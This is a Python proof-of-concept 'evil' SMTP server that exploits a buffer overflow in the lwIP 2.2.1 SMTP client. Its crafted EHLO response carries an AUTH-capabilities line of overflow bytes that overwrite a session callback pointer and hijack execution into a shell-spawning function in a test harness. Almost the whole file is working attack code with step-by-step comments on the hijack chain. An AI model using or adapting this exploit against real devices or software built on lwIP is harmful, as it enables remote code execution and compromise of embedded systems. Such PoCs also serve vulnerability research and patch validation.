#!/usr/bin/env python3
"""
Malicious SMTP server for the lwIP 2.2.1 SMTP-client AUTH-line overflow PoC.

It speaks just enough of SMTP to get the lwIP client through EHLO, then
returns a multiline EHLO response whose AUTH-capabilities line is the
overflow payload. The payload comes from `./victim --print-payload`,
which inspects the harness's own struct layout and emits the exact
bytes required to overwrite struct smtp_session::callback_fn with the
address of pwn() inside the harness binary.

Usage:
    ./evil_server.py 127.0.0.1 2525

In a second terminal:
    ./victim 127.0.0.1 2525
"""

import socket
import subprocess
import sys


def get_payload():
    """Run the victim binary with --print-payload and pull out the bytes."""
    out = subprocess.check_output(["./victim", "--print-payload"], text=True)
    payload_hex = None
    pwn_addr = None
    for line in out.splitlines():
        if line.startswith("PAYLOAD_HEX "):
            payload_hex = line.split(" ", 1)[1].strip()
        elif line.startswith("PWN_ADDR "):
            pwn_addr = line.split(" ", 1)[1].strip()
    if payload_hex is None:
        raise RuntimeError("victim did not emit PAYLOAD_HEX")
    payload = bytes.fromhex(payload_hex)
    if b"\r" in payload or b"\n" in payload:
        raise RuntimeError(
            "payload contains CR or LF -- pbuf_memfind would terminate "
            "the AUTH line early. Rebuild victim until pwn() lands on a "
            "CR/LF-free address (try a small main.c edit, or relink)."
        )
    return payload, pwn_addr


def recvline(conn, timeout=2.0):
    conn.settimeout(timeout)
    data = b""
    while b"\r\n" not in data:
        try:
            chunk = conn.recv(1024)
        except socket.timeout:
            break
        if not chunk:
            break
        data += chunk
    return data


def serve_once(host, port, payload, pwn_addr):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind((host, port))
    s.listen(1)
    print(f"[evil] listening on {host}:{port}")
    print(f"[evil] payload  : {len(payload)} bytes")
    print(f"[evil] pwn addr : {pwn_addr}")
    conn, addr = s.accept()
    print(f"[evil] connect from {addr[0]}:{addr[1]}")

    # 1. Greeting -- lwIP's SMTP client expects '220 ...' to advance from
    #    SMTP_NULL into HELO/EHLO.
    conn.sendall(b"220 evil.local ESMTP ready\r\n")

    # 2. Client sends EHLO <ip>.
    greeting = recvline(conn)
    print(f"[evil] <- {greeting!r}")
    if not greeting.upper().startswith(b"EHLO"):
        print("[evil] expected EHLO; aborting")
        conn.close(); s.close(); return

    # 3. EHLO response: a normal multiline ending in '250 OK', except the
    #    AUTH-capabilities line is our binary overflow payload. lwIP's
    #    smtp_prepare_auth_or_mail() will pbuf_strstr 'AUTH ', pbuf_memfind
    #    the next '\r\n', and copy everything in between into tx_buf.
    #    Because (crlf - auth) > SMTP_TX_BUF_LEN, the copy overflows.
    response = b""
    response += b"250-evil.local Hello\r\n"
    response += b"250-SIZE 1000000\r\n"
    response += b"250-" + payload + b"\r\n"   # <-- the bomb
    response += b"250 OK\r\n"
    print(f"[evil] -> EHLO response ({len(response)} bytes, "
          f"AUTH line carries {len(payload)} attacker-controlled bytes)")
    conn.sendall(response)

    # 4. After the overflow corrupts callback_fn, lwIP will try to send
    #    AUTH LOGIN/PLAIN or MAIL FROM next. We don't care what it sends;
    #    we just want the session to close so smtp_free() calls callback_fn.
    #    Drain a bit then drop the connection.
    try:
        conn.settimeout(0.5)
        for _ in range(8):
            chunk = conn.recv(4096)
            if not chunk:
                break
            print(f"[evil] <- {chunk!r}")
    except socket.timeout:
        pass

    print("[evil] dropping connection -> lwIP's smtp_tcp_err -> "
          "smtp_free -> hijacked callback_fn -> pwn() -> /bin/sh")
    conn.close()
    s.close()


def main():
    if len(sys.argv) != 3:
        print(f"usage: {sys.argv[0]} <bind_ip> <bind_port>", file=sys.stderr)
        sys.exit(2)
    host = sys.argv[1]
    port = int(sys.argv[2])
    payload, pwn_addr = get_payload()
    serve_once(host, port, payload, pwn_addr)


if __name__ == "__main__":
    main()
